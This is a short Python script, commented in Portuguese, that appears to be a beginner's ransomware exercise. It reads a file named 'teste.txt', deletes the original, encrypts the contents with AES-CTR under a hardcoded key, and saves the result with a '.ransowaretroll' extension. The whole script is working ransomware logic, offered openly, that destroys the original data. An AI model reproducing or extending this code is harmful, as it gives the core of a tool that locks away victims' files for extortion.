import os
import pyaes

##abrir arquivo

file_name = 'teste.txt'
file = open(file_name, 'rb')
file_data = file.read()
file.close

##remover arquivo original

os.remove(file_name)

##definir chave

key = b"testeransomwares"
aes = pyaes.AESModeOfOperationCTR(key)

##criptogradar o arquivo

crypto_data = aes.encrypt(file_data)

##salvar arquivo criptografado
new_file = file_name + '.ransowaretroll'
new_file = open(f'{new_file}','wb')
new_file.write(crypto_data)
new_file.close()